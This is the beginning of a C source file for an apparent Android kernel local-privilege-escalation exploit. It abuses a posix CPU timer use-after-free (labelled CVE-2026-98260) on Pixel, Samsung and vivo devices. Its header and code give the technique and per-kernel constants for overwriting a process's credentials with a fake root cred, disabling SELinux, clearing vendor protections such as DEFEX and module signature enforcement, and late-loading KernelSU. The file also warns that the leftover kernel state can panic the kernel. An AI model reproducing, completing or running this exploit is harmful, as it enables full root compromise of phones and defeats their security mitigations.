/*
 * CVE-2026-98260 - posix cpu timers: uid-0 shell + KernelSU late-load
 * Target : Google Pixel 7a (lynx), Pixel 9a (tegu), Pixel 10 series
 * Kernel : 6.1.162-android14-11-g9dd05ae3a1de-ab16261587
 *          6.6.127-android15-8-g91d825611104-ab16252310 (Pixel 10)
 * SELinux: Enforcing
 * Patches: absent (android14-6.1-sp fix 88d31f5e5a98 landed 2026-10-15)
 * Mitig. : KASLR=on SMEP=on SMAP=on PAN=on; KASAN compiled but disabled
 *
 * Ported from the PLZ110 6.12.69 version.  The trigger mechanics are the
 * same; every build-dependent constant below comes from the factory
 * vmlinux (kallsyms/BTF) and /proc/slabinfo on the running device.  The
 * profile is selected at startup from the kernel banner and page size, so
 * one binary handles lynx, both tegu kernel variants and the Pixel 10.
 *
 * Two endgames:
 *
 *   default / shell / verify
 *     Two in-place zero writes to the child's real cred: uid/gid, then
 *     euid/egid.  The child wakes already root, skips setuid(0) (vendor
 *     credential guards kill that transition), and execs sh -> uid 0 in
 *     u:r:shell:s0 with the full capability set that execve gives euid 0.
 *     The saved uid stays 2000, so resuid reads 0/0/2000.
 *
 *   fake
 *     Point task->cred at a fake full-capability cred in the reclaimed
 *     slab page and disable SELinux.  The wait child must not call
 *     setuid() itself: task->cred is the fake cred while task->real_cred
 *     is still the original, and commit_creds() BUG_ONs on that mismatch.
 *     It forks instead; copy_creds() hands the worker a private cred with
 *     cred == real_cred and a real SELinux blob, so the worker can safely
 *     normalize uid/gid.  The worker then execs ksud late-load, which
 *     finds the installed KernelSU, KernelSU-Next, SukiSU Ultra or
 *     ReSukiSU (now BakaSU) libksud.so -- including repackaged
 *     managers with randomized
 *     package names or renamed libraries -- and loads that manager's
 *     android14-6.1 module.
 *     In Samsung mode (--samsung) there is no discovery: the ksud the app
 *     downloaded for this build is used, the manager package is pinned to
 *     me.weishu.kernelsu, and DEFEX/kdp are handled by the vendor endgame
 *     below.
 *     The parent parks with its socket buffers holding the fake cred page.
 *
 * The trigger leaves a stale timerqueue node; every failed plant parks
 * without reaping (a reaped uncontrolled node panics this kernel).  Reboot
 * is the only cleanup.  Event ids and the linear-map base are discovered at
 * runtime; the tracefs metadata files are root-only on most builds, so the
 * ids are learned from a capture and only cross-checked when the id file can
 * be read.
 */
#define _GNU_SOURCE
#include <stdio.h>
#include <stdarg.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <errno.h>
#include <fcntl.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdint.h>
#include <stdatomic.h>
#include <time.h>
#include <pthread.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <sys/socket.h>
#include <sys/syscall.h>
#include <sys/wait.h>
#include <sys/prctl.h>
#include <sys/resource.h>
#include <sys/stat.h>
#include <sys/utsname.h>
#include <sys/system_properties.h>

#define TR "/sys/kernel/tracing"
#define CPU_TRIG 2
#define NTIMERS 4096
#define VICTIM_IDX 2048
#define PREFILL_TIMERS 4096
#define VMA_COUNT 50000
#define HELPER_STACK (1 << 20)
#define LOCKERS 3

/*
 * App <-> binary interface version.  Bump it whenever the arguments or the
 * conf schema change incompatibly, and pass the same value from UserService.
 * The conf-driven rewrite is protocol 2; protocol 3 adds the Samsung
 * DEFEX/KDP endgame.  An older app starts the binary
 * without --conf/--protocol, which the binary detects and refuses.
 */
#define APP_PROTOCOL 3
#define EXIT_OLD_APP 78

/*
 * Zero-terminated form of the protocol handshake, so the app can recognise a
 * compatible binary by scanning its bytes without executing it.  Keep the
 * literal "TIMER_PROTOCOL=<n>" shape: UserService searches for it.
 */
#define STRINGIFY_(x) #x
#define STRINGIFY(x) STRINGIFY_(x)
#define TIMER_PROTOCOL_MARKER "TIMER_PROTOCOL=" STRINGIFY(APP_PROTOCOL)
/*
 * Feature marker for the Samsung endgame.  The app scans the installed
 * binary for this literal before it selects a Samsung profile: a binary
 * without it is a generic build and would treat --samsung as a mode name.
 */
#define TIMER_SAMSUNG_MARKER "TIMER_SAMSUNG=1"
/*
 * Feature marker for --force.  Same idea as the Samsung marker: an app that
 * offers the switch scans for this literal and only passes the flag to a
 * binary that carries it, so an older binary is never handed an argument it
 * would have to parse as a mode name.
 */
#define TIMER_FORCE_MARKER "TIMER_FORCE=1"
/*
 * Samsung mode late-loads the KernelSU ksud the app downloaded for this
 * exact build.  Both published families (upstream KernelSU v3.2.5 with the
 * Root My Galaxy patch, and diabl0w/KernelSU samsung-v2.2) share the upstream
 * package name, so a profile that points at any other manager package is
 * rejected instead of silently late-loading a mismatched ksud.  Which family
 * the binary pairs with is the app's business: it downloads the matching
 * pair, and the module only accepts the manager certificate it was built
 * against.
 */
#define SAMSUNG_MANAGER_PACKAGE "me.weishu.kernelsu"

/*
 * Build-dependent constants, loaded from a HOCON conf at runtime.
 *
 * The conf-driven layout and the per-kernel profiles come from
 * https://github.com/rikumi/TimerRoot (see the conf directory).  A profile is
 * selected by the app from `uname -r` plus the userspace page size; the
 * binary re-checks both before it touches anything so a stale or wrong conf
 * is refused instead of corrupting the kernel.
 */
struct target_profile
{
    char name[96];
    char release[160];
    /* Optional prefix form for Samsung builds whose uname -r carries a
     * firmware suffix.  Only used when the profile explicitly sets it. */
    char release_prefix[160];
    char ksu_kmi[64];
    /* Samsung endgame: diabl0w/KernelSU manager package and the DEFEX
     * creds_fast_hash table address (unslid). */
    char samsung_package[96];
    unsigned long long defex_creds_hash;
    int samsung_mode;
    unsigned long page_size;
    unsigned int page_shift;
    unsigned int slab_order;
    unsigned long slab_size;
    unsigned long long static_timer_site;
    /* Legacy 21-bit tail of timer_site (derived in load_conf, kept so an old
     * conf loads identically).  No scan matches it: the runtime filter is the
     * page offset, see SITE_PAGE_OFF. */
    unsigned long long timer_site_low21;
    unsigned long long selinux_state_static;
    unsigned long long panic_on_warn_static;
    /* Still the 21-bit tail (conf key and F6 bound); scan_task_allocs()
     * compares its page offset, which survives the KASLR slide. */
    unsigned long long copy_process_low21;
    unsigned long long root_user_static;
    unsigned long long init_user_ns_static;
    unsigned long long init_ucounts_static;
    unsigned long long init_groups_static;
    /* Plausible [min, max) range of the linear map on this VA layout. */
    unsigned long long linear_min;
    unsigned long long linear_max;
    /* cred/task_struct layout (BTF). */
    unsigned long long cred_uid_off;
    unsigned long long cred_euid_off;
    unsigned long long cred_req;
    unsigned long long cred_alloc;
    unsigned long long cred_size;
    unsigned long long task_cred_off;
    /* Fake cred placement below the reclaimed k_itimer rb_node. */
    unsigned long long fake_cred_off;
    unsigned long long fake_caps_off;
    unsigned long long fake_security_off;
    unsigned long long fake_user_off;
    unsigned long long fake_user_ns_off;
    unsigned long long fake_ucounts_off;
    unsigned long long fake_groups_off;
    int cred_cap_count;
    /* Build-specific pieces that used to be #defines. */
    unsigned long long timer_alloc;
    /* Offset of the cpu_timer rb node inside struct k_itimer (BTF). */
    unsigned long long timer_node_off;
    unsigned long long task_alloc_bytes;
    unsigned long long fullcap;
    unsigned long long selinux_blob_off;
    unsigned long long selinux_sid_kernel;
    /* 5.15/6.1 free order-1 slab pages through the PCP lists.  The
     * mm_page_free event still fires, but those profiles also gate the
     * spray on /proc/slabinfo to confirm the victim's timers are gone. */
    int pcp_free;
    /* Distance from `call_site` to `bytes_req` in a raw kmem_cache_alloc
     * trace record.  android17 (6.18) inserted a __data_loc `name` between
     * `ptr` and `bytes_req`, so the distance is 0x18 there and 0x10 on
     * 6.1/6.6/6.12.  `bytes_alloc` is always 8 bytes after `bytes_req`
     * and `ptr` is always 8 bytes after `call_site`. */
    unsigned long long alloc_req_off;
    /*
     * Optional vivo vendor guards.  Every field defaults to zero, and a
     * zero field skips that step, so non-vivo profiles are untouched.
     */
    unsigned long long vr_tp_sys_exit_funcs; /* __tracepoint_sys_exit + 0x48 */
    unsigned long long sig_enforce;          /* bool; write 0 at sym - 7 */
    unsigned long long module_blacklist;     /* charp array; clear qword */
    unsigned long long kptr_restrict;        /* int; write 0 */
    unsigned long long perf_event_paranoid;  /* int; write 0 */
    unsigned long long module_notify_list;   /* blocking_notifier_head */
    /* Optional for the tracefs hooks_defend reader (runtime module). */
    unsigned long long modules_static;       /* struct list_head modules */
    unsigned long long load_module_static;   /* load_module() text */
};

static struct target_profile g_cfg;
static const struct target_profile *g_tgt = &g_cfg;
static int g_conf_overflow;
static char g_device[128] = "unknown";
static char g_kernel[256] = "unknown";

#define PAGE (g_tgt->page_size)
#define PAGE_SHIFT (g_tgt->page_shift)
#define SLAB_ORDER (g_tgt->slab_order)
#define SLAB_SIZE (g_tgt->slab_size)
/* bytes_req/bytes_alloc sit this far after call_site in a raw record. */
#define ALLOC_REQ_OFF (g_tgt->alloc_req_off)
/* ...and this far after `ptr`, which is 8 bytes after call_site. */
#define ALLOC_PTR_TO_REQ (g_tgt->alloc_req_off - 8)
/* posix_timers_cache is order-1 (8K) on 4K pages, order-0 (16K) on 16K. */
#define SLAB_MASK (~(unsigned long long)(SLAB_SIZE - 1))
#define SLAB_OFF_MASK ((unsigned long long)(SLAB_SIZE - 1))
#define LINEAR_MIN (g_tgt->linear_min)
#define LINEAR_MAX (g_tgt->linear_max)
#define SOCKBUF SLAB_SIZE
#define STATIC_TIMER_SITE (g_tgt->static_timer_site)
/* The arm64 KASLR slide's low 21 bits follow the physical load address
 * (MIN_KIMG_ALIGN in map_kernel.c), so only the page offset (low 12 bits; a
 * 4K kernel's tail 21 bits are not invariant) and the allocation size are
 * stable at runtime.  timer_site_low21 stays for conf compatibility. */
#define SITE_PAGE_OFF (STATIC_TIMER_SITE & 0xfffULL)
#define SELINUX_STATE_STATIC (g_tgt->selinux_state_static)
#define PANIC_ON_WARN_STATIC (g_tgt->panic_on_warn_static)
#define COPY_PROCESS_LOW21 (g_tgt->copy_process_low21)
#define COPY_PROCESS_PAGE_OFF (COPY_PROCESS_LOW21 & 0xfffULL)
#define ROOT_USER_STATIC (g_tgt->root_user_static)
#define INIT_USER_NS_STATIC (g_tgt->init_user_ns_static)
#define INIT_UCOUNTS_STATIC (g_tgt->init_ucounts_static)
#define INIT_GROUPS_STATIC (g_tgt->init_groups_static)

/* vivo vendor guards (all optional, see target_profile). */
#define VR_TP_FUNCS_STATIC (g_tgt->vr_tp_sys_exit_funcs)
#define SIG_ENFORCE_STATIC (g_tgt->sig_enforce)
#define MODULE_BLACKLIST_STATIC (g_tgt->module_blacklist)
#define KPTR_RESTRICT_STATIC (g_tgt->kptr_restrict)
#define PERF_PARANOID_STATIC (g_tgt->perf_event_paranoid)
#define MODULE_NOTIFY_LIST_STATIC (g_tgt->module_notify_list)
#define MODULES_STATIC (g_tgt->modules_static)
#define LOAD_MODULE_STATIC (g_tgt->load_module_static)
#define MODULE_NOTIFY_HEAD 0x40ULL

/*
 * Plant kinds beyond the original zero/fake pair.  They let run_plant()
 * compute a target from the slide it captures itself (the first plant has no
 * slide yet).  Numbers 0 and 2 keep their old meaning.
 */
#define PLANT_ZERO 0
#define PLANT_PTR 1
#define PLANT_FAKE 2
#define PLANT_VRTP 3
#define PLANT_SIGCHK 4
#define PLANT_BLACKLIST 5
#define PLANT_KPTR 6
#define PLANT_PERF 7
#define PLANT_NOTIFY 8
#define PLANT_SELINUX 9
#define CRED_CAP_EFFECTIVE (FAKE_CAPS_OFF + 0x10)

/* cred_jar: sizeof(struct cred) and kmem_cache size, from BTF. */
#define TIMER_ALLOC (g_tgt->timer_alloc)
#define TIMER_NODE_OFF (g_tgt->timer_node_off)
#define CRED_REQ (g_tgt->cred_req)
#define CRED_ALLOC (g_tgt->cred_alloc)
#define CRED_SIZE (g_tgt->cred_size)

#define CRED_UID_OFF (g_tgt->cred_uid_off)
#define CRED_EUID_OFF (g_tgt->cred_euid_off)
/* Samsung DEFEX: creds_fast_hash is an 8-byte pointer array indexed by pid. */
#define DEFEX_CREDS_HASH_STATIC (g_tgt->defex_creds_hash)

/* task_struct / cred layout (BTF). */
#define OFF_TASK_CRED (g_tgt->task_cred_off)
#define TASK_ALLOC_BYTES (g_tgt->task_alloc_bytes)
#define FULLCAP (g_tgt->fullcap)

/* SELinux is the only LSM using a cred blob here; fill 32 bytes from the
 * conf's blob offset.  Offset 0 (the default for these profiles) covers both
 * the 0x0 and 0x8 field orderings in one write. */
#define SELINUX_BLOB_OFF (g_tgt->selinux_blob_off)
#define SELINUX_SID_KERNEL ((unsigned)g_tgt->selinux_sid_kernel)
/*
 * Fake cred offset from the stale rb_node.
 *
 * With node[8] (rb_right) = 0 and node[0x10] (rb_left) = dest, rb_erase
 * takes the "left child only" path and does:
 *     *dest              = node[0]      -> task->cred = node[0]
 *     *(node[0] + 8)     = dest         -> writes into the fake cred
 * and posix_cpu_timers_exit then clears node[0x20].
 *
 * Upstream overlays the cred on the node (offset 0).  That works on 6.12
 * because cred.euid is at +0x18 there.  On this 6.1 image cred.usage is a
 * 4-byte atomic_t, so cred.euid sits at +0x10 -- exactly the field the
 * erase needs for `dest`.  Overlaying at 0 would therefore give the child
 * euid = high32(dest) = 0xffffff88.
 *
 * Placing the cred at node+0x18 avoids every write the erase performs:
 *     node[0]   = fake cred address (published as task->cred)
 *     node[0x10]= dest (outside the cred)
 *     node[0x20]= zeroed by the exit path -> a uid/gid word, which must be 0
 *
 * 6.1 cred (4-byte atomic usage), fake = node + 0x18:
 *     +0x00 usage  +0x04 uid    +0x08 gid    +0x0c suid
 *     +0x10 sgid   +0x14 euid   +0x18 egid   +0x1c fsuid
 *     +0x20 fsgid  +0x24 securebits
 *     +0x28..+0x50 cap_inh/prm/eff/bset/ambient
 *     +0x78 security +0x80 user +0x88 user_ns +0x90 ucounts +0x98 groups
 *
 * 6.6 cred (8-byte usage), fake = node + 0x18:
 *     +0x00 usage  +0x08 uid    +0x0c gid    +0x10 suid
 *     +0x14 sgid   +0x18 euid   +0x1c egid   +0x20 fsuid
 *     +0x24 fsgid  +0x28 securebits
 *     +0x30..+0x58 cap_inh/prm/eff/bset/ambient
 *     +0x80 security +0x88 user +0x90 user_ns +0x98 ucounts +0xa0 groups
 *
 * uid is repaired by the later zero write at fake+CRED_UID_OFF; euid and the
 * caps are never touched by the erase.
 */
#define FAKE_CRED_OFF (g_tgt->fake_cred_off)
#define FAKE_CAPS_OFF (g_tgt->fake_caps_off)
#define FAKE_SECURITY_OFF (g_tgt->fake_security_off)
#define FAKE_USER_OFF (g_tgt->fake_user_off)
#define FAKE_USER_NS_OFF (g_tgt->fake_user_ns_off)
#define FAKE_UCOUNTS_OFF (g_tgt->fake_ucounts_off)
#define FAKE_GROUPS_OFF (g_tgt->fake_groups_off)

/*
 * HOCON conf loader.  JSON is a subset, so `key = value` lines are enough;
 * `#` and `//` comments are stripped.  The field names are the ones used by
 * rikumi/TimerRoot's conf/ directory.
 */
static void conf_defaults(void)
{
    memset(&g_cfg, 0, sizeof(g_cfg));
    /* Defaults describe the 6.6/6.12 cred layout and a 4K/order-1 slab.
     * A 6.1 profile overrides every cred offset explicitly. */
    g_cfg.page_size = 4096;
    g_cfg.page_shift = 12;
    g_cfg.slab_order = 1;
    g_cfg.slab_size = 8192;
    g_cfg.linear_min = 0xffffff0000000000ULL;
    g_cfg.linear_max = 0xffffffc000000000ULL;
    g_cfg.fake_security_off = 0x80;
    g_cfg.fake_user_off = 0x88;
    g_cfg.fake_user_ns_off = 0x90;
    g_cfg.fake_ucounts_off = 0x98;
    g_cfg.fake_groups_off = 0xa0;
    g_cfg.cred_euid_off = 0x18;
    g_cfg.fake_caps_off = 0x30;
    g_cfg.cred_cap_count = 5;
    g_cfg.fake_cred_off = 0x18;
    g_cfg.timer_alloc = 0x108;
    g_cfg.timer_node_off = 0x78;
    /* 6.1/6.6/6.12 put bytes_req 0x10 after call_site; 6.18 adds `name`. */
    g_cfg.alloc_req_off = 0x10;
    g_cfg.task_alloc_bytes = 0x12c0;
    g_cfg.fullcap = 0x1ffffffffffULL;
    g_cfg.selinux_blob_off = 0x0;
    g_cfg.selinux_sid_kernel = 1;
    snprintf(g_cfg.samsung_package, sizeof(g_cfg.samsung_package),
             SAMSUNG_MANAGER_PACKAGE);
    g_conf_overflow = 0;
}

static void parse_conf_line(char *line)
{
    char *p, *key, *val, *hash, *slash;
    unsigned long long num;

    hash = strchr(line, '#');
    if (hash)
        *hash = '\0';
    slash = strstr(line, "//");
    if (slash)
        *slash = '\0';

    key = line;
    while (*key == ' ' || *key == '\t')
        key++;
    val = strchr(key, '=');
    if (!val)
        return;
    *val = '\0';
    val++;
    for (p = key + strlen(key) - 1; p >= key && (*p == ' ' || *p == '\t'); p--)
        *p = '\0';
    while (*val == ' ' || *val == '\t')
        val++;
    if (!*val)
        return;

    if (*val == '"')
    {
        char *end = strchr(val + 1, '"');
        if (!end)
            return;
        *end = '\0';
        val++;
        if (!strcmp(key, "release"))
            snprintf(g_cfg.release, sizeof(g_cfg.release), "%s", val);
        else if (!strcmp(key, "release_prefix"))
            snprintf(g_cfg.release_prefix, sizeof(g_cfg.release_prefix),
                     "%s", val);
        else if (!strcmp(key, "ksu_kmi"))
            snprintf(g_cfg.ksu_kmi, sizeof(g_cfg.ksu_kmi), "%s", val);
        else if (!strcmp(key, "samsung_package"))
            snprintf(g_cfg.samsung_package,
                     sizeof(g_cfg.samsung_package), "%s", val);
        return;
    }

    errno = 0;
    num = strtoull(val, NULL, 0);
    if (errno == ERANGE)
    {
        fprintf(stderr,
                "[-] conf value for '%s' does not fit in 64 bits: %s"
                " (a kernel virtual address is 16 hex digits)\n",
                key, val);
        g_conf_overflow = 1;
        return;
    }

    if (!strcmp(key, "timer_site")) g_cfg.static_timer_site = num;
    else if (!strcmp(key, "timer_alloc")) g_cfg.timer_alloc = num;
    else if (!strcmp(key, "timer_node_off")) g_cfg.timer_node_off = num;
    else if (!strcmp(key, "cred_req")) g_cfg.cred_req = num;
    else if (!strcmp(key, "cred_alloc")) g_cfg.cred_alloc = num;
    else if (!strcmp(key, "cred_size")) g_cfg.cred_size = num;
    else if (!strcmp(key, "cred_uid_off")) g_cfg.cred_uid_off = num;
    else if (!strcmp(key, "cred_euid_off")) g_cfg.cred_euid_off = num;
    else if (!strcmp(key, "cred_security_off")) g_cfg.fake_security_off = num;
    else if (!strcmp(key, "cred_user_off")) g_cfg.fake_user_off = num;
    else if (!strcmp(key, "cred_userns_off")) g_cfg.fake_user_ns_off = num;
    else if (!strcmp(key, "cred_ucounts_off")) g_cfg.fake_ucounts_off = num;
    else if (!strcmp(key, "cred_group_off")) g_cfg.fake_groups_off = num;
    else if (!strcmp(key, "fake_cred_off")) g_cfg.fake_cred_off = num;
    else if (!strcmp(key, "cred_cap_off")) g_cfg.fake_caps_off = num;
    else if (!strcmp(key, "cred_cap_count")) g_cfg.cred_cap_count = (int)num;
    else if (!strcmp(key, "selinux_state")) g_cfg.selinux_state_static = num;
    else if (!strcmp(key, "panic_on_warn")) g_cfg.panic_on_warn_static = num;
    else if (!strcmp(key, "task_cred_off")) g_cfg.task_cred_off = num;
    else if (!strcmp(key, "copy_process_low21")) g_cfg.copy_process_low21 = num;
    else if (!strcmp(key, "task_alloc_bytes")) g_cfg.task_alloc_bytes = num;
    else if (!strcmp(key, "fullcap")) g_cfg.fullcap = num;
    else if (!strcmp(key, "root_user")) g_cfg.root_user_static = num;
    else if (!strcmp(key, "init_user_ns")) g_cfg.init_user_ns_static = num;
    else if (!strcmp(key, "init_ucounts")) g_cfg.init_ucounts_static = num;
    else if (!strcmp(key, "init_groups")) g_cfg.init_groups_static = num;
    else if (!strcmp(key, "selinux_blob_off")) g_cfg.selinux_blob_off = num;
    else if (!strcmp(key, "selinux_sid_kernel")) g_cfg.selinux_sid_kernel = num;
    else if (!strcmp(key, "page_size")) g_cfg.page_size = (unsigned long)num;
    else if (!strcmp(key, "page_shift")) g_cfg.page_shift = (unsigned int)num;
    else if (!strcmp(key, "slab_order")) g_cfg.slab_order = (unsigned int)num;
    else if (!strcmp(key, "slab_size")) g_cfg.slab_size = (unsigned long)num;
    else if (!strcmp(key, "linear_min")) g_cfg.linear_min = num;
    else if (!strcmp(key, "linear_max")) g_cfg.linear_max = num;
    else if (!strcmp(key, "pcp_free")) g_cfg.pcp_free = (int)num;
    else if (!strcmp(key, "alloc_req_off")) g_cfg.alloc_req_off = num;
    else if (!strcmp(key, "defex_creds_hash"))
        g_cfg.defex_creds_hash = num;
    else if (!strcmp(key, "samsung_mode")) g_cfg.samsung_mode = (int)num;
    else if (!strcmp(key, "vr_tp_sys_exit_funcs"))
        g_cfg.vr_tp_sys_exit_funcs = num;
    else if (!strcmp(key, "sig_enforce")) g_cfg.sig_enforce = num;
    else if (!strcmp(key, "module_blacklist"))
        g_cfg.module_blacklist = num;
    else if (!strcmp(key, "kptr_restrict")) g_cfg.kptr_restrict = num;
    else if (!strcmp(key, "perf_event_paranoid"))
        g_cfg.perf_event_paranoid = num;
    else if (!strcmp(key, "module_notify_list"))
        g_cfg.module_notify_list = num;
    else if (!strcmp(key, "modules")) g_cfg.modules_static = num;
    else if (!strcmp(key, "load_module")) g_cfg.load_module_static = num;
}

/* A kernel release may or may not carry the "-4k" userspace suffix. */
static int release_matches(const char *a, const char *b)
{
    size_t la = strlen(a), lb = strlen(b);

    if (!strcmp(a, b))
        return 1;
    if (la > 3 && !strcmp(a + la - 3, "-4k"))
        la -= 3;
    if (lb > 3 && !strcmp(b + lb - 3, "-4k"))
        lb -= 3;
    return la == lb && !strncmp(a, b, la);
}

/*
 * Explicit prefix form, used only by profiles that set release_prefix.
 * Every Samsung profile has a firmware-specific suffix after the kernel
 * version, so exact matching cannot work across firmware updates.  The
 * prefix ends at a '-' boundary so "6.1.162-android14" cannot accidentally
 * match "6.1.162-android140".
 */
static int release_prefix_matches(const char *prefix, const char *running)
{
    size_t lp = strlen(prefix);

    if (!lp || strncmp(prefix, running, lp))
        return 0;
    return running[lp] == '\0' || running[lp] == '-';
}

/*
 * --force is set from argv but read by load_conf(), which runs before main's
 * argument loop reaches the flag, so the state has to be declared above it.
 * logf() is likewise forward-declared here for the same reason.
 */
static int g_force;
static void logf(const char *fmt, ...);

static int load_conf(const char *path)
{
    FILE *f;
    char line[512];
    const char *base;

    conf_defaults();
    f = fopen(path, "r");
    if (!f)
    {
        fprintf(stderr, "[-] cannot open conf: %s\n", path);
        return -1;
    }
    while (fgets(line, sizeof(line), f))
        parse_conf_line(line);
    fclose(f);

    if (g_conf_overflow)
        return -1;
    /*
     * Required fields are never relaxed, with or without --force.  A zeroed
     * offset does not produce a failed plant, it writes the endgame over
     * whatever happens to sit at that address, so a conf missing one is a
     * broken conf rather than a mismatched one.
     */
    if (!g_cfg.static_timer_site || !g_cfg.selinux_state_static ||
        !g_cfg.task_cred_off || !g_cfg.copy_process_low21 ||
        !g_cfg.task_alloc_bytes || !g_cfg.ksu_kmi[0] || !g_cfg.cred_req ||
        !g_cfg.cred_alloc || !g_cfg.root_user_static ||
        !g_cfg.init_user_ns_static || !g_cfg.init_ucounts_static ||
        !g_cfg.init_groups_static || !g_cfg.fake_security_off ||
        !g_cfg.fake_user_off || !g_cfg.fake_user_ns_off ||
        !g_cfg.fake_ucounts_off || !g_cfg.fake_groups_off ||
        !g_cfg.fake_cred_off || !g_cfg.fake_caps_off ||
        g_cfg.cred_cap_count <= 0)
    {
        fprintf(stderr, "[-] conf missing required fields: %s\n", path);
        return -1;
    }
    if (!g_cfg.cred_size)
        g_cfg.cred_size = g_cfg.cred_req;
    /*
     * Legacy: no profile writes this key any more.  The scan matches the page
     * offset (STATIC_TIMER_SITE & 0xfff), which survives the KASLR slide; the
     * low 21 bits do not, because arm64 6.18 takes the slide's bottom 21 bits
     * from the image's physical load address (`pa_base % MIN_KIMG_ALIGN` in
     * arch/arm64/kernel/pi/map_kernel.c).  Keep the field derived so an old
     * conf carrying it still loads identically.
     */
    g_cfg.timer_site_low21 = g_cfg.static_timer_site & 0x1fffffULL;

    /*
     * Identity mismatches below are what --force relaxes: they say "this
     * profile belongs to another kernel", which is exactly the case it exists
     * for.  Each one is logged with both values so the resulting run can be
     * read as "ran anyway, here is how far off it was".
     */
    if (g_cfg.release[0] && !release_matches(g_cfg.release, g_kernel))
    {
        if (!g_force)
        {
            fprintf(stderr, "[-] conf release mismatch: conf=%s running=%s\n",
                    g_cfg.release, g_kernel);
            return -1;
        }
        logf("[force] conf release mismatch: conf=%s running=%s"
             " - running anyway\n", g_cfg.release, g_kernel);
    }
    if (g_cfg.release_prefix[0] &&
        !release_prefix_matches(g_cfg.release_prefix, g_kernel))
    {
        if (!g_force)
        {
            fprintf(stderr, "[-] conf release prefix mismatch: conf=%s"
                    " running=%s\n", g_cfg.release_prefix, g_kernel);
            return -1;
        }
        logf("[force] conf release prefix mismatch: conf=%s running=%s"
             " - running anyway\n", g_cfg.release_prefix, g_kernel);
    }
    if (g_cfg.samsung_mode && !g_cfg.defex_creds_hash)
    {
        if (!g_force)
        {
            fprintf(stderr,
                    "[-] samsung profile missing defex_creds_hash: %s\n", path);
            return -1;
        }
        logf("[force] samsung profile missing defex_creds_hash - the DEFEX"
             " clear will write to offset 0 and is likely to fail\n");
    }
    if (g_cfg.samsung_mode &&
        strcmp(g_cfg.samsung_package, SAMSUNG_MANAGER_PACKAGE) != 0)
    {
        if (!g_force)
        {
            fprintf(stderr,
                    "[-] samsung profile targets %s; Samsung mode requires"
                    " the diabl0w/KernelSU build (%s)\n",
                    g_cfg.samsung_package, SAMSUNG_MANAGER_PACKAGE);
            return -1;
        }
        logf("[force] samsung profile targets %s, not %s - running anyway\n",
             g_cfg.samsung_package, SAMSUNG_MANAGER_PACKAGE);
    }
    if (g_cfg.page_size != (unsigned long)sysconf(_SC_PAGESIZE))
    {
        if (!g_force)
        {
            fprintf(stderr,
                    "[-] conf page size mismatch: conf=%lu running=%ld\n",
                    g_cfg.page_size, sysconf(_SC_PAGESIZE));
            return -1;
        }
        /*
         * PAGE is a compile-time-shaped macro over g_tgt->page_size and feeds
         * SLAB_MASK and every offset derived from it, so this one is not a
         * cosmetic difference: the plant will look for a slab at a period the
         * kernel does not use.  It is still the user's call under --force.
         */
        logf("[force] conf page size mismatch: conf=%lu running=%ld - every"
             " slab offset is derived from it, expect the plant to miss\n",
             g_cfg.page_size, sysconf(_SC_PAGESIZE));
    }
    if (!g_cfg.page_size || !g_cfg.slab_size ||
        (g_cfg.page_size & (g_cfg.page_size - 1)) ||
        (g_cfg.slab_size & (g_cfg.slab_size - 1)))
    {
        fprintf(stderr, "[-] conf page/slab size is not a power of two\n");
        return -1;
    }

    /*
     * Structural sanity that keeps a coherent plant possible at all.  These
     * are fatal under --force too: a slab that is not page_size << slab_order
     * cannot be "tried anyway" - the run would write outside the object it
     * just freed.
     */
    if (g_force)
    {
        if (g_cfg.slab_size != ((unsigned long)g_cfg.page_size <<
                                g_cfg.slab_order))
        {
            fprintf(stderr, "[-] --force: slab_size %#lx != page_size %#lx <<"
                    " slab_order %u; this profile cannot describe a slab,"
                    " refusing\n", g_cfg.slab_size,
                    (unsigned long)g_cfg.page_size, g_cfg.slab_order);
            return -1;
        }
    }

    base = strrchr(path, '/');
    snprintf(g_cfg.name, sizeof(g_cfg.name), "%s", base ? base + 1 : path);
    return 0;
}

/*
 * F6 profile invariants.  Every one of these is a property of the conf file,
 * not of the running device, so a failure here means the profile itself is
 * wrong.  Nothing in this function touches the kernel.
 */
static void logf(const char *fmt, ...);

static int selfcheck_profile(void)
{
    int bad = 0;
    unsigned long long ss = SLAB_SIZE;

    logf("[selfcheck] profile=%s release=%s\n", g_cfg.name, g_cfg.release);

#define CHECK(cond, fmt, ...)                                   \
    do                                                          \
    {                                                           \
        if (cond)                                               \
            logf("[selfcheck] ok   " fmt "\n", ##__VA_ARGS__);    \
        else                                                    \
        {                                                       \
            logf("[selfcheck] FAIL " fmt "\n", ##__VA_ARGS__);    \
            bad++;                                              \
        }                                                       \
    } while (0)

    CHECK(ss == ((unsigned long long)PAGE << SLAB_ORDER),
          "slab_size %#llx == page_size << slab_order (%#llx)",
          ss, (unsigned long long)PAGE << SLAB_ORDER);
    CHECK(STATIC_TIMER_SITE && (STATIC_TIMER_SITE & 3) == 0,
          "timer_site %#llx is a 4-byte-aligned text address",
          (unsigned long long)STATIC_TIMER_SITE);
    CHECK(COPY_PROCESS_LOW21 && COPY_PROCESS_LOW21 < 0x200000ULL,
          "copy_process_low21 %#llx fits in 21 bits",
          (unsigned long long)COPY_PROCESS_LOW21);
    logf("[selfcheck] info runtime site match: page offset timer=%#llx "
         "copy_process=%#llx (the 21-bit tail follows KASLR)\n",
         SITE_PAGE_OFF, COPY_PROCESS_PAGE_OFF);
    CHECK(CRED_UID_OFF == 4 || CRED_UID_OFF == 8,
          "cred_uid_off %#llx is the cred.usage width (4 or 8)",
          (unsigned long long)CRED_UID_OFF);
    /*
     * The endgame zeroes uid/gid and then euid/egid with two 8-byte writes.
     * struct cred always has uid, gid, suid, sgid between them, so the
     * effective word is the real one plus 0x10 on both the 6.1 (usage 4)
     * and the 6.6 (usage 8) layout.  If a future layout breaks that, the
     * euid write lands on suid/sgid and the child wakes with euid 2000.
     */
    CHECK(CRED_EUID_OFF == CRED_UID_OFF + 0x10,
          "cred_euid_off %#llx == cred_uid_off %#llx + 0x10",
          (unsigned long long)CRED_EUID_OFF,
          (unsigned long long)CRED_UID_OFF);
    CHECK(FAKE_CRED_OFF == 0x18,
          "fake_cred_off %#llx == 0x18", (unsigned long long)FAKE_CRED_OFF);
    CHECK(FAKE_CAPS_OFF >= 0x28,
          "fake_caps_off %#llx >= 0x28 (c[5] overlay must not hit securebits)",
          (unsigned long long)FAKE_CAPS_OFF);
    CHECK(CRED_REQ < CRED_ALLOC,
          "cred_req %#llx < cred_alloc %#llx",
          (unsigned long long)CRED_REQ, (unsigned long long)CRED_ALLOC);
